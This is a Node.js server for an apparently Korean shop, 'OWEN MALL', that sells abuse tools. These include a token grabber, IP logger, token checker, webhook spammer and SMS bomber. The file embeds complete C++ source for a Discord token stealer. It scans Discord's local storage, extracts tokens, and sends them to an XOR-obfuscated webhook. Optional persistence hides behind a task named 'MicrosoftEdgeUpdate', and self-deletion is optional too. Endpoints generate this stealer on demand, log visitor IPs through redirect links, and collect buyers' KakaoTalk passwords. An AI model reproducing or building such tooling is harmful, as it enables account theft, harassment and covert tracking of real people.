'use strict';

const express = require('express');
const crypto = require('crypto');
const fetch = require('node-fetch');

const app = express();
app.disable('x-powered-by');
app.use(express.json({ limit: '35mb' }));

const PORT = Number(process.env.PORT) || 10000;
const HOST = '0.0.0.0';
const ALLOWED_ORIGIN = process.env.ALLOWED_ORIGIN || '';
const SEED_USER = process.env.ADMIN_USER || 'owen';
const FIXED_PASSWORD = process.env.ADMIN_PASSWORD || '';
const SALE_WEBHOOK = process.env.SALE_WEBHOOK || '';
const TRUST_PROXY = process.env.TRUST_PROXY === '1';
const IS_PROD = process.env.NODE_ENV === 'production';
const MAX_FILE_BYTES = 18 * 1024 * 1024;
const MAX_FILE_STORE = 200 * 1024 * 1024;
const MAX_ORDERS = 10000;
const MAX_ACCOUNTS = 1000;
const MAX_SESSIONS_PER_USER = 10;
const MAX_SESSIONS_TOTAL = 5000;
const MAX_JOB_LOG = 500;

process.on('uncaughtException', (e) => { console.error('[FATAL]', e); process.exit(1); });
process.on('unhandledRejection', (e) => console.error('[REJECT]', e));

app.use((req, res, next) => {
  res.setHeader('X-Content-Type-Options', 'nosniff');
  res.setHeader('X-Frame-Options', 'DENY');
  res.setHeader('Referrer-Policy', 'no-referrer');
  res.setHeader('Permissions-Policy', 'geolocation=(), microphone=(), camera=()');
  res.setHeader('Content-Security-Policy',
    "default-src 'self'; script-src 'self' 'unsafe-inline'; style-src 'self' 'unsafe-inline'; img-src 'self' data:; connect-src 'self'; frame-ancestors 'none'");
  if (ALLOWED_ORIGIN) {
    res.setHeader('Access-Control-Allow-Origin', ALLOWED_ORIGIN);
    res.setHeader('Vary', 'Origin');
  }
  next();
});

const rateBuckets = new Map();
function rateLimit(key, limit, windowMs) {
  const now = Date.now();
  let b = rateBuckets.get(key);
  if (!b || now > b.reset) { b = { count: 0, reset: now + windowMs }; rateBuckets.set(key, b); }
  b.count++;
  return b.count <= limit;
}
function clientIp(req) {
  if (TRUST_PROXY) {
    const xff = (req.headers['x-forwarded-for'] || '').split(',')[0].trim();
    if (xff) return xff;
  }
  return (req.socket && req.socket.remoteAddress) || req.ip || 'unknown';
}

/* ── 상태 ── */
const state = {
  accounts: new Map(),
  sessions: new Map(),
  products: [
    {
      id: 'bot-hosting',
      name: '봇 운영 대행',
      price: 30000,
      requiresAccount: true,
      desc: '구매자 카톡 계정으로 로그인해서 봇 세팅·운영까지 대행. 주문 시 계정 넘기면 관리자가 세팅.',
      fileName: 'bot-hosting-guide.txt',
      content: '봇 운영 대행 안내\n\n1. 주문 시 카톡 아이디/비번/메모 입력\n2. 입금 확인 후 관리자가 로그인 세팅\n3. 운영 시작되면 잠금키 전달\n'
    },
    {
      id: 'ip-logger',
      name: 'IP Logger',
      price: 5000,
      desc: '짧은 링크로 방문자 IP·UA 수집. 디스코드 웹훅 알림 + 방문 로그 페이지.',
      fileName: 'ip-logger.txt',
      content: 'IP Logger 사용 안내\n\n- 링크 생성 후 URL 배포\n- 방문 시 IP/UA 자동 수집\n- 웹훅 설정하면 즉시 알림\n'
    },
    {
      id: 'grabber',
      name: '그랩퍼 (grabber.cpp)',
      price: 8000,
      desc: '디스코드 Local Storage 토큰 추출 C++ 빌드. 웹훅 암호화 포함, 재부팅 지속/자동삭제 옵션.',
      fileName: 'grabber-info.txt',
      content: '그랩퍼 빌드 안내\n\n- 그랩퍼 탭에서 웹훅 주소 입력\n- 파일 만들기 → grabber.cpp 다운로드\n- 빌드 후 실행하면 토큰이 웹훅으로 전송\n'
    },
    {
      id: 'token-checker',
      name: '토큰검사기',
      price: 5000,
      desc: '디스코드 토큰 유효성 검사 + 결제수단 확인 옵션. 결과 로그 출력.',
      fileName: 'token-checker.txt',
      content: '토큰검사기 사용 안내\n\n- 토큰 목록 입력\n- 검사 실행\n- 유효/무효 결과 로그 확인\n'
    },
    {
      id: 'nitro-sniper',
      name: '니트로 스나이퍼',
      price: 10000,
      desc: '토큰 + 채널 감시하며 니트로 코드 키워드 자동 수집.',
      fileName: 'nitro-sniper.txt',
      content: '니트로 스나이퍼 사용 안내\n\n- 토큰, 채널 ID, 키워드 입력\n- 켜기 → 감시 시작\n- 수집된 코드는 로그에 출력\n'
    },
    {
      id: 'webhook-spammer',
      name: '웹훅 스패머',
      price: 5000,
      desc: '다수 웹훅 URL에 메시지 반복 전송. 임베드 옵션, 스레드 조절.',
      fileName: 'webhook-spammer.txt',
      content: '웹훅 스패머 사용 안내\n\n- URL 목록, 메시지 목록 입력\n- 횟수/스레드 설정\n- 스팸 시작\n'
    },
    {
      id: 'sms-bomber',
      name: '문자 폭탄',
      price: 10000,
      desc: '전화번호 대상 문자 대량 발송. 딜레이·스레드·프록시 설정, 제외 사이트 지정.',
      fileName: 'sms-bomber.txt',
      content: '문자 폭탄 사용 안내\n\n- 대상 전화번호 목록 입력\n- 딜레이/스레드 조절\n- 프록시 설정\n- 시작\n'
    }
  ],
  ordersById: new Map(),
  ordersByCode: new Map(),
  files: new Map(),
  fileStoreBytes: 0,
  links: new Map(),
  ipLogs: [],
  jobs: new Map(),
  logs: { sms: [], webhook: [], nitro: [], token: [] },
  smsPassword: crypto.randomBytes(6).toString('hex'),
  tokenPassword: crypto.randomBytes(6).toString('hex'),
  nextRotation: Date.now() + 3 * 60 * 60 * 1000
};

/* ── 시드 관리자 계정 ── */
const seedPassword = FIXED_PASSWORD || crypto.randomBytes(16).toString('hex');
state.accounts.set(SEED_USER, {
  username: SEED_USER,
  password: seedPassword,
  role: 'owner',
  createdAt: Date.now()
});
console.log('========================================');
console.log('ADMIN ACCOUNT');
console.log(' username :', SEED_USER);
console.log(' password :', seedPassword);
console.log(FIXED_PASSWORD ? ' (from ADMIN_PASSWORD env)' : ' (RANDOM — set ADMIN_PASSWORD to pin)');
if (IS_PROD && !FIXED_PASSWORD) console.warn('WARN: NODE_ENV=production with no ADMIN_PASSWORD — seed password rotates on every restart');
console.log('========================================');

function rotateAutomationKeys() {
  state.smsPassword = crypto.randomBytes(6).toString('hex');
  state.tokenPassword = crypto.randomBytes(6).toString('hex');
  state.nextRotation = Date.now() + 3 * 60 * 60 * 1000;
}
setInterval(rotateAutomationKeys, 3 * 60 * 60 * 1000);

setInterval(() => {
  const now = Date.now();
  for (const [t, s] of state.sessions) if (now > s.exp) state.sessions.delete(t);
  for (const [k, b] of rateBuckets) if (now > b.reset) rateBuckets.delete(k);
}, 60 * 1000);

/* ── 유틸 ── */
function safeEqual(a, b) {
  const ba = Buffer.from(String(a));
  const bb = Buffer.from(String(b));
  if (ba.length !== bb.length) return false;
  return crypto.timingSafeEqual(ba, bb);
}
function auth(req, res, next) {
  const t = req.headers['x-admin-token'];
  const s = t && state.sessions.get(t);
  if (s && Date.now() < s.exp) { req.session = s; return next(); }
  if (s) state.sessions.delete(t);
  return res.status(401).json({ error: 'unauthorized' });
}
function adminAuth(req, res, next) {
  return auth(req, res, function () {
    if (req.session.role === 'owner' || req.session.role === 'admin') return next();
    return res.status(403).json({ error: 'admin only' });
  });
}
function findProduct(id) { return state.products.find(p => p.id === id); }
function validHttpUrl(u) { try { const p = new URL(u); return p.protocol === 'http:' || p.protocol === 'https:'; } catch { return false; } }
const WEBHOOK_RE = /^https:\/\/(discord|discordapp)\.com\/api\/webhooks\/\d+\/[\w-]+$/;

function capOrder(order) {
  state.ordersById.set(order.orderId, order);
  state.ordersByCode.set(order.code, order);
  if (state.ordersById.size > MAX_ORDERS) {
    const oldest = state.ordersById.keys().next().value;
    const o = state.ordersById.get(oldest);
    state.ordersById.delete(oldest);
    if (o && state.ordersByCode.get(o.code) === o) state.ordersByCode.delete(o.code);
  }
}
function purgeSessionsFor(user) {
  for (const [t, s] of state.sessions) if (s.user === user) state.sessions.delete(t);
}
function capSessionsFor(user) {
  const mine = [];
  for (const [t, s] of state.sessions) if (s.user === user) mine.push(t);
  if (mine.length <= MAX_SESSIONS_PER_USER) return;
  for (let i = 0; i < mine.length - MAX_SESSIONS_PER_USER; i++) state.sessions.delete(mine[i]);
}
function capSessionsTotal() {
  while (state.sessions.size > MAX_SESSIONS_TOTAL) {
    const oldest = state.sessions.keys().next().value;
    state.sessions.delete(oldest);
  }
}

/* ── Grabber C++ 템플릿 ── */
const GRABBER_TEMPLATE = [
  '#define _CRT_SECURE_NO_WARNINGS',
  '#include <windows.h>',
  '#include <winhttp.h>',
  '#include <shlobj.h>',
  '#include <fstream>',
  '#include <sstream>',
  '#include <string>',
  '#include <vector>',
  '#include <regex>',
  '#include <filesystem>',
  '#pragma comment(lib, "winhttp.lib")',
  '#pragma comment(lib, "shell32.lib")',
  'namespace fs = std::filesystem;',
  'static const unsigned char kEnc[] = { __WEBHOOK_BYTES__ };',
  'static const unsigned char kKey = __KEY__;',
  'std::wstring GetAppData() {',
  ' PWSTR p = nullptr;',
  ' if (FAILED(SHGetKnownFolderPath(FOLDERID_RoamingAppData, 0, nullptr, &p))) return L"";',
  ' std::wstring out(p); CoTaskMemFree(p); return out;',
  '}',
  'std::string Narrow(const std::wstring& w) {',
  ' if (w.empty()) return {};',
  ' int n = WideCharToMultiByte(CP_UTF8, 0, w.data(), (int)w.size(), nullptr, 0, nullptr, nullptr);',
  ' std::string s(n, \'\\0\');',
  ' WideCharToMultiByte(CP_UTF8, 0, w.data(), (int)w.size(), s.data(), n, nullptr, nullptr);',
  ' return s;',
  '}',
  'std::wstring Widen(const std::string& s) {',
  ' if (s.empty()) return {};',
  ' int n = MultiByteToWideChar(CP_UTF8, 0, s.data(), (int)s.size(), nullptr, 0);',
  ' std::wstring w(n, L\'\\0\');',
  ' MultiByteToWideChar(CP_UTF8, 0, s.data(), (int)s.size(), w.data(), n);',
  ' return w;',
  '}',
  'std::wstring GetWebhook() {',
  ' std::string s;',
  ' for (size_t i = 0; i < sizeof(kEnc); ++i) s.push_back((char)(kEnc[i] ^ kKey));',
  ' return Widen(s);',
  '}',
  'std::string ReadBinary(const fs::path& p) {',
  ' std::ifstream f(p, std::ios::binary);',
  ' if (!f) return {};',
  ' std::ostringstream ss; ss << f.rdbuf(); return ss.str();',
  '}',
  'std::vector<std::string> Extract(const std::string& blob) {',
  ' std::vector<std::string> hits;',
  ' static const std::regex re(R"((mfa\.[\w-]{80,90}|[\w-]{24,26}\.[\w-]{6}\.[\w-]{25,110}))");',
  ' for (auto it = std::sregex_iterator(blob.begin(), blob.end(), re); it != std::sregex_iterator(); ++it) {',
  ' std::string t = it->str(); bool dup = false;',
  ' for (auto& h : hits) if (h == t) { dup = true; break; }',
  ' if (!dup) hits.push_back(t);',
  ' }',
  ' return hits;',
  '}',
  'std::string JsonEscape(const std::string& s) {',
  ' std::string o; o.reserve(s.size() + 8);',
  ' for (char c : s) {',
  ' if (c == \'"\' || c == \'\\\\\') { o.push_back(\'\\\\\'); o.push_back(c); }',
  ' else if (c == \'\\n\') o += "\\\\n";',
  ' else if (c == \'\\r\') o += "\\\\r";',
  ' else o.push_back(c);',
  ' }',
  ' return o;',
  '}',
  'bool PostJson(const std::wstring& url, const std::string& utf8Body) {',
  ' URL_COMPONENTS uc{ sizeof(uc) };',
  ' wchar_t host[256]{}, path[2048]{};',
  ' uc.lpszHostName = host; uc.dwHostNameLength = 256;',
  ' uc.lpszUrlPath = path; uc.dwUrlPathLength = 2048;',
  ' if (!WinHttpCrackUrl(url.c_str(), 0, 0, &uc)) return false;',
  ' HINTERNET s = WinHttpOpen(L"Microsoft Windows/10.0", WINHTTP_ACCESS_TYPE_DEFAULT_PROXY, WINHTTP_NO_PROXY_NAME, WINHTTP_NO_PROXY_BYPASS, 0);',
  ' if (!s) return false;',
  ' HINTERNET c = WinHttpConnect(s, host, uc.nPort, 0);',
  ' if (!c) { WinHttpCloseHandle(s); return false; }',
  ' DWORD flags = (uc.nScheme == INTERNET_SCHEME_HTTPS) ? WINHTTP_FLAG_SECURE : 0;',
  ' HINTERNET r = WinHttpOpenRequest(c, L"POST", path, nullptr, WINHTTP_NO_REFERER, WINHTTP_DEFAULT_ACCEPT_TYPES, flags);',
  ' if (!r) { WinHttpCloseHandle(c); WinHttpCloseHandle(s); return false; }',
  ' WinHttpAddRequestHeaders(r, L"Content-Type: application/json\\r\\n", (DWORD)-1, WINHTTP_ADDREQ_FLAG_ADD | WINHTTP_ADDREQ_FLAG_REPLACE);',
  ' BOOL ok = WinHttpSendRequest(r, WINHTTP_NO_ADDITIONAL_HEADERS, 0, (LPVOID)utf8Body.data(), (DWORD)utf8Body.size(), (DWORD)utf8Body.size(), 0);',
  ' if (ok) ok = WinHttpReceiveResponse(r, nullptr);',
  ' WinHttpCloseHandle(r); WinHttpCloseHandle(c); WinHttpCloseHandle(s);',
  ' return ok != FALSE;',
  '}',
  'int WINAPI WinMain(HINSTANCE, HINSTANCE, LPSTR, int) {',
  ' wchar_t self[MAX_PATH]{};',
  ' GetModuleFileNameW(NULL, self, MAX_PATH);',
  '#ifdef PERSIST',
  ' std::wstring cmd = L"schtasks /create /tn \\"MicrosoftEdgeUpdate\\" /tr \\"";',
  ' cmd += self; cmd += L"\\" /sc onlogon /f";',
  ' std::string cmdN = Narrow(cmd); WinExec(cmdN.c_str(), SW_HIDE);',
  '#endif',
  ' std::wstring appdata = GetAppData();',
  ' std::vector<std::wstring> roots = {',
  ' appdata + L"\\\\discord\\\\Local Storage\\\\leveldb",',
  ' appdata + L"\\\\discordcanary\\\\Local Storage\\\\leveldb",',
  ' appdata + L"\\\\discordptb\\\\Local Storage\\\\leveldb",',
  ' appdata + L"\\\\Lightcord\\\\Local Storage\\\\leveldb",',
  ' appdata + L"\\\\DiscordDevelopment\\\\Local Storage\\\\leveldb",',
  ' };',
  ' std::vector<std::string> all;',
  ' std::error_code ec;',
  ' for (auto& r : roots) {',
  ' if (!fs::exists(r, ec)) continue;',
  ' for (auto& e : fs::directory_iterator(r, ec)) {',
  ' std::string name = e.path().filename().string();',
  ' if (name.size() < 4) continue;',
  ' std::string ext = name.substr(name.size() - 4);',
  ' if (ext != ".ldb" && ext != ".log") continue;',
  ' for (auto& h : Extract(ReadBinary(e.path()))) {',
  ' bool dup = false;',
  ' for (auto& a : all) if (a == h) { dup = true; break; }',
  ' if (!dup) all.push_back(h);',
  ' }',
  ' }',
  ' }',
  ' if (!all.empty()) {',
  ' std::string body = "{\\"content\\":\\"**tokens**\\\\n";',
  ' for (auto& t : all) body += "\\x60" + JsonEscape(t) + "\\x60\\\\n";',
  ' body += "\\"}";',
  ' PostJson(GetWebhook(), body);',
  ' }',
  '#ifdef SELFDELETE',
  ' MoveFileExW(self, NULL, MOVEFILE_DELAY_UNTIL_REBOOT);',
  '#endif',
  ' return 0;',
  '}'
].join('\n');

/* ── 회원가입 / 로그인 / 계정 ── */
app.post('/api/signup', (req, res) => {
  const ip = clientIp(req);
  if (!rateLimit('signup:' + ip, 5, 10 * 60 * 1000)) return res.status(429).json({ error: 'too many attempts' });
  const b = req.body || {};
  const username = String(b.username || '').trim();
  const password = String(b.password || '');
  if (!/^[A-Za-z0-9_]{3,24}$/.test(username)) return res.status(400).json({ error: '아이디는 영문/숫자 3~24자' });
  if (password.length < 6) return res.status(400).json({ error: '비밀번호는 6자 이상' });
  if (state.accounts.has(username)) return res.status(409).json({ error: '이미 있는 아이디' });
  if (state.accounts.size >= MAX_ACCOUNTS) return res.status(400).json({ error: '계정 한도 도달' });

  state.accounts.set(username, { username, password, role: 'user', createdAt: Date.now() });
  const token = crypto.randomBytes(24).toString('hex');
  state.sessions.set(token, { user: username, role: 'user', exp: Date.now() + 3 * 60 * 60 * 1000 });
  capSessionsFor(username);
  capSessionsTotal();
  res.json({ token, username, role: 'user', expiresInMs: 3 * 60 * 60 * 1000 });
});

app.post('/api/login', (req, res) => {
  const ip = clientIp(req);
  if (!rateLimit('login:' + ip, 8, 60 * 1000)) return res.status(429).json({ error: 'too many attempts' });
  const { username, password } = req.body || {};
  const acct = state.accounts.get(String(username || SEED_USER));
  if (!acct || !password || !safeEqual(password, acct.password)) {
    return res.status(401).json({ error: 'wrong credentials' });
  }
  const token = crypto.randomBytes(24).toString('hex');
  state.sessions.set(token, { user: acct.username, role: acct.role, exp: Date.now() + 3 * 60 * 60 * 1000 });
  capSessionsFor(acct.username);
  capSessionsTotal();
  res.json({ token, username: acct.username, role: acct.role, expiresInMs: 3 * 60 * 60 * 1000 });
});

app.post('/api/logout', auth, (req, res) => {
  state.sessions.delete(req.headers['x-admin-token']);
  res.json({ ok: true });
});

app.get('/api/admin/info', adminAuth, (req, res) => {
  res.json({
    accounts: [...state.accounts.values()].map(a => ({ username: a.username, role: a.role, createdAt: a.createdAt })),
    smsPassword: state.smsPassword,
    tokenPassword: state.tokenPassword,
    nextRotationMs: Math.max(0, state.nextRotation - Date.now())
  });
});

app.post('/api/admin/accounts', adminAuth, (req, res) => {
  const { username, password, role } = req.body || {};
  if (!username || !password) return res.status(400).json({ error: 'username + password required' });
  if (String(password).length < 4) return res.status(400).json({ error: 'password too short' });
  if (state.accounts.has(username)) return res.status(409).json({ error: 'username exists' });
  state.accounts.set(username, {
    username: String(username),
    password: String(password),
    role: role === 'owner' ? 'owner' : 'admin',
    createdAt: Date.now()
  });
  res.json({ ok: true, username });
});

app.post('/api/admin/password', adminAuth, (req, res) => {
  const { username, password } = req.body || {};
  const acct = state.accounts.get(username);
  if (!acct) return res.status(404).json({ error: 'no such account' });
  if (!password || String(password).length < 4) return res.status(400).json({ error: 'password too short' });
  acct.password = String(password);
  res.json({ ok: true });
});

app.delete('/api/admin/accounts/:username', adminAuth, (req, res) => {
  const u = req.params.username;
  if (u === SEED_USER) return res.status(400).json({ error: 'cannot delete seed owner' });
  if (!state.accounts.has(u)) return res.status(404).json({ error: 'not found' });
  state.accounts.delete(u);
  purgeSessionsFor(u);
  res.json({ ok: true });
});

/* ── 상점 / 주문 ── */
app.get('/api/products', (req, res) => {
  res.json(state.products.map(p => ({
    id: p.id, name: p.name, price: p.price, desc: p.desc,
    requiresAccount: !!p.requiresAccount
  })));
});

app.post('/api/order', async (req, res) => {
  if (!rateLimit('order:' + clientIp(req), 30, 60000)) return res.status(429).json({ error: 'too many requests' });
  const body = req.body || {};
  const prod = findProduct(body.productId);
  if (!prod) return res.status(404).json({ error: 'product not found' });

  let by = '';
  const tk = req.headers['x-admin-token'];
  const ss = tk && state.sessions.get(tk);
  if (ss && Date.now() < ss.exp) by = ss.user;

  let kakaoId = '';
  let kakaoPw = '';
  let note = '';
  if (prod.requiresAccount) {
    kakaoId = String(body.kakaoId || '').trim().slice(0, 120);
    kakaoPw = String(body.kakaoPw || '').trim().slice(0, 120);
    note = String(body.note || '').trim().slice(0, 500);
    if (!kakaoId || !kakaoPw) return res.status(400).json({ error: 'kakaoId + kakaoPw required' });
  }

  const orderId = 'OW' + crypto.randomBytes(4).toString('hex').toUpperCase();
  const code = 'CODE-' + crypto.randomBytes(3).toString('hex').toUpperCase();
  const unlockKey = crypto.randomBytes(16).toString('hex');

  const order = {
    orderId, code, unlockKey,
    by,
    productId: prod.id, productName: prod.name, price: prod.price,
    productFileName: prod.fileName,
    productFileId: prod.fileId || null,
    productContent: prod.content || '',
    kakaoId, kakaoPw, note,
    status: 'pending', paid: false, createdAt: Date.now()
  };
  capOrder(order);

  if (SALE_WEBHOOK) {
    let msg = '**신규 주문**\n' +
      '주문번호: ' + orderId + '\n' +
      '상품: ' + prod.name + ' (' + prod.price + '원)\n' +
      '구매코드: ' + code + '\n';
    if (by) msg += '주문자: ' + by + '\n';
    if (kakaoId) msg += '카톡 아이디: ' + kakaoId + '\n카톡 비번: ' + kakaoPw + '\n';
    if (note) msg += '메모: ' + note + '\n';
    msg += '입금확인 후 잠금키: ' + unlockKey;

    fetch(SALE_WEBHOOK, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ content: msg }),
      timeout: 5000
    }).catch(() => {});
  }

  res.json({ orderId, code, productName: prod.name, price: prod.price, status: 'pending' });
});

app.post('/api/order/verify', (req, res) => {
  const order = state.ordersByCode.get(req.body && req.body.code);
  if (!order) return res.status(404).json({ error: 'invalid code' });
  if (!order.paid) return res.json({ status: 'pending', message: '입금 확인 대기중입니다.' });
  const prod = findProduct(order.productId);
  res.json({
    status: 'paid',
    fileName: (prod && prod.fileName) || order.productFileName || 'file.bin',
    downloadUrl: '/api/download/' + order.orderId
  });
});

app.get('/api/download/:orderId', (req, res) => {
  const order = state.ordersById.get(req.params.orderId);
  const key = req.headers['x-unlock-key'];
  if (!order || !order.paid || !key || !safeEqual(order.unlockKey, key)) return res.status(403).send('forbidden');

  const prod = findProduct(order.productId);
  const fileId = (prod && prod.fileId) || order.productFileId;
  if (fileId && state.files.has(fileId)) {
    const f = state.files.get(fileId);
    res.setHeader('Content-Disposition', 'attachment; filename="' + f.name + '"');
    return res.type(f.mime || 'application/octet-stream').send(f.buffer);
  }
  const fileName = (prod && prod.fileName) || order.productFileName || 'file.bin';
  const content = prod ? (prod.content || '') : (order.productContent || '');
  res.setHeader('Content-Disposition', 'attachment; filename="' + fileName + '"');
  res.type('text/plain').send(content);
});

/* ── 관리자: 주문 / 업로드 / 상품 편집 ── */
app.get('/api/admin/orders', adminAuth, (req, res) => {
  const list = [...state.ordersById.values()]
    .sort((a, b) => b.createdAt - a.createdAt)
    .map(o => ({
      orderId: o.orderId, code: o.code, unlockKey: o.unlockKey,
      by: o.by || '',
      productId: o.productId, productName: o.productName, price: o.price,
      kakaoId: o.kakaoId || '', kakaoPw: o.kakaoPw || '', note: o.note || '',
      status: o.status, paid: o.paid, createdAt: o.createdAt
    }));
  res.json(list);
});

app.post('/api/admin/confirm', adminAuth, (req, res) => {
  const order = state.ordersById.get(req.body && req.body.orderId);
  if (!order) return res.status(404).json({ error: 'not found' });
  order.paid = true;
  order.status = 'paid';
  res.json({ ok: true, orderId: order.orderId });
});

app.post('/api/admin/upload', adminAuth, (req, res) => {
  const body = req.body || {};
  if (!body.name || !body.dataBase64) return res.status(400).json({ error: 'name + dataBase64 required' });
  const buffer = Buffer.from(body.dataBase64, 'base64');
  if (buffer.length > MAX_FILE_BYTES) return res.status(413).json({ error: 'file too large' });
  while (state.fileStoreBytes + buffer.length > MAX_FILE_STORE && state.files.size) {
    const oldest = state.files.keys().next().value;
    const f = state.files.get(oldest);
    state.fileStoreBytes -= f.buffer.length;
    state.files.delete(oldest);
  }
  const fileId = 'F' + crypto.randomBytes(6).toString('hex');
  state.files.set(fileId, { name: String(body.name), mime: body.mime || 'application/octet-stream', buffer });
  state.fileStoreBytes += buffer.length;
  res.json({ fileId, size: buffer.length });
});

app.get('/api/admin/products', adminAuth, (req, res) => {
  res.json(state.products.map(p => ({
    id: p.id, name: p.name, price: p.price, desc: p.desc,
    requiresAccount: !!p.requiresAccount, fileName: p.fileName
  })));
});

app.post('/api/admin/products', adminAuth, (req, res) => {
  const b = req.body || {};
  if (!b.id || !b.name || !b.price) return res.status(400).json({ error: 'id + name + price required' });
  if (!(Number(b.price) > 0)) return res.status(400).json({ error: 'price must be > 0' });
  if (findProduct(b.id)) return res.status(409).json({ error: 'id exists' });
  state.products.push({
    id: String(b.id),
    name: String(b.name),
    price: Number(b.price),
    desc: String(b.desc || ''),
    requiresAccount: !!b.requiresAccount,
    fileName: String(b.fileName || b.id + '.txt'),
    content: b.content ? String(b.content) : '',
    fileId: b.fileId || null
  });
  res.json({ ok: true, id: b.id });
});

app.put('/api/admin/products/:id', adminAuth, (req, res) => {
  const prod = findProduct(req.params.id);
  if (!prod) return res.status(404).json({ error: 'product not found' });
  const b = req.body || {};
  if (b.name !== undefined) {
    const nm = String(b.name).trim().slice(0, 120);
    if (!nm) return res.status(400).json({ error: 'name required' });
    prod.name = nm;
  }
  if (b.price !== undefined) {
    const pr = Number(b.price);
    if (!(pr > 0)) return res.status(400).json({ error: 'price must be > 0' });
    prod.price = pr;
  }
  if (b.desc !== undefined) prod.desc = String(b.desc).slice(0, 500);
  if (b.requiresAccount !== undefined) prod.requiresAccount = !!b.requiresAccount;
  if (b.fileName !== undefined) {
    const fn = String(b.fileName).slice(0, 120);
    if (fn) prod.fileName = fn;
  }
  if (b.content !== undefined) prod.content = String(b.content);
  res.json({ ok: true, id: prod.id });
});

app.post('/api/admin/products/:id/attach', adminAuth, (req, res) => {
  const prod = findProduct(req.params.id);
  if (!prod) return res.status(404).json({ error: 'product not found' });
  const { fileId } = req.body || {};
  if (!state.files.has(fileId)) return res.status(404).json({ error: 'file not found' });
  prod.fileId = fileId;
  prod.fileName = state.files.get(fileId).name;
  res.json({ ok: true, id: prod.id, fileId, fileName: prod.fileName });
});

app.delete('/api/admin/products/:id', adminAuth, (req, res) => {
  const i = state.products.findIndex(p => p.id === req.params.id);
  if (i === -1) return res.status(404).json({ error: 'not found' });
  state.products.splice(i, 1);
  res.json({ ok: true });
});

/* ── Grabber ── */
app.post('/api/grabber', adminAuth, (req, res) => {
  if (!rateLimit('grab:' + clientIp(req), 20, 60000)) return res.status(429).json({ error: 'rate limited' });
  const { webhook, persist, selfdelete } = req.body || {};
  if (!webhook || !WEBHOOK_RE.test(webhook)) return res.status(400).json({ error: 'invalid webhook url' });
  try {
    const key = crypto.randomInt(1, 256);
    const bytes = Array.from(Buffer.from(webhook, 'utf8'))
      .map(b => '0x' + (b ^ key).toString(16).padStart(2, '0'))
      .join(', ');
    let src = GRABBER_TEMPLATE.replace('__WEBHOOK_BYTES__', bytes).replace('__KEY__', String(key));
    const defines = [];
    if (persist) defines.push('#define PERSIST');
    if (selfdelete) defines.push('#define SELFDELETE');
    if (defines.length) src = defines.join('\n') + '\n' + src;
    res.setHeader('Content-Type', 'application/x-c++src; charset=utf-8');
    res.setHeader('Content-Disposition', 'attachment; filename="grabber.cpp"');
    res.send(src);
  } catch (e) {
    console.error('grabber build error:', e);
    res.status(500).json({ error: 'build failed' });
  }
});

/* ── IP Logger ── */
app.post('/api/links', adminAuth, (req, res) => {
  if (state.links.size >= 200) return res.status(400).json({ error: 'link limit reached' });
  const { url, webhook } = req.body || {};
  if (!url || !validHttpUrl(url)) return res.status(400).json({ error: 'invalid url' });
  if (webhook && !WEBHOOK_RE.test(webhook)) return res.status(400).json({ error: 'invalid webhook' });
  const id = crypto.randomBytes(4).toString('hex');
  state.links.set(id, { id, url, webhook: webhook || '', visits: 0, logs: [] });
  res.json({ id, shortUrl: req.protocol + '://' + req.get('host') + '/l/' + id });
});

app.get('/api/links', adminAuth, (req, res) => res.json([...state.links.values()]));

app.delete('/api/links/:id', adminAuth, (req, res) => {
  state.links.delete(req.params.id);
  res.json({ ok: true });
});

app.get('/l/:id', (req, res) => {
  const link = state.links.get(req.params.id);
  if (!link) return res.status(404).send('not found');
  link.visits++;
  const entry = { ip: clientIp(req), ua: (req.headers['user-agent'] || '').slice(0, 300), time: Date.now() };
  link.logs.push(entry);
  if (link.logs.length > 500) link.logs.shift();
  state.ipLogs.push({ linkId: link.id, ...entry });
  if (state.ipLogs.length > 1000) state.ipLogs.shift();
  if (link.webhook) {
    fetch(link.webhook, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ content: '**방문** ' + link.id + '\nIP: ' + entry.ip + '\nUA: ' + entry.ua }),
      timeout: 5000
    }).catch(() => {});
  }
  res.redirect(link.url);
});

app.get('/api/iplogs', adminAuth, (req, res) => res.json(state.ipLogs.slice(-200)));
app.delete('/api/iplogs', adminAuth, (req, res) => { state.ipLogs.length = 0; res.json({ ok: true }); });

/* ── Job ── */
app.post('/api/job/:kind/start', adminAuth, (req, res) => {
  const kind = req.params.kind;
  if (!['sms', 'webhook', 'nitro', 'token'].includes(kind)) return res.status(400).json({ error: 'bad kind' });
  state.jobs.set(kind, { running: true, stop: false, started: Date.now() });
  const log = state.logs[kind];
  log.push({ start: true, time: Date.now() });
  if (log.length > MAX_JOB_LOG) log.shift();
  res.json({ ok: true });
});

app.post('/api/job/:kind/stop', adminAuth, (req, res) => {
  const job = state.jobs.get(req.params.kind);
  if (job) {
    job.stop = true;
    const log = state.logs[req.params.kind];
    log.push({ stop: true, time: Date.now() });
    if (log.length > MAX_JOB_LOG) log.shift();
  }
  res.json({ ok: true });
});

app.get('/api/job/:kind/log', adminAuth, (req, res) => res.json(state.logs[req.params.kind] || []));
app.delete('/api/job/:kind/log', adminAuth, (req, res) => {
  if (state.logs[req.params.kind]) state.logs[req.params.kind].length = 0;
  res.json({ ok: true });
});

app.get('/health', (req, res) => res.json({ status: 'ok', uptime: process.uptime() }));

/* ── 프론트엔드 ── */
const HTML = [
  '<!DOCTYPE html>',
  '<html lang="ko">',
  '<head>',
  '<meta charset="UTF-8">',
  '<meta name="viewport" content="width=device-width, initial-scale=1.0">',
  '<title>OWEN MALL</title>',
  '<style>',
  ' :root { --bg:#0d0f12; --panel:#15181d; --border:#252a33; --text:#e6e8eb; --muted:#8b93a1; --accent:#6767ff; --ok:#3ecf8e; --err:#ff4d5e; }',
  ' * { box-sizing:border-box; }',
  ' body { margin:0; background:var(--bg); color:var(--text); font-family:system-ui,-apple-system,"Segoe UI",sans-serif; }',
  ' header { display:flex; align-items:center; justify-content:space-between; padding:14px 20px; border-bottom:1px solid var(--border); background:var(--panel); }',
  ' h1 { font-size:18px; margin:0; }',
  ' .badge { font-size:12px; color:var(--muted); }',
  ' nav { display:flex; flex-wrap:wrap; gap:6px; padding:12px 20px; border-bottom:1px solid var(--border); background:var(--panel); }',
  ' nav button { background:transparent; color:var(--muted); border:1px solid var(--border); padding:6px 12px; border-radius:6px; cursor:pointer; font-size:13px; }',
  ' nav button.active { color:var(--text); border-color:var(--accent); background:#6767ff22; }',
  ' main { padding:20px; max-width:1100px; margin:0 auto; }',
  ' section { display:none; }',
  ' section.active { display:block; }',
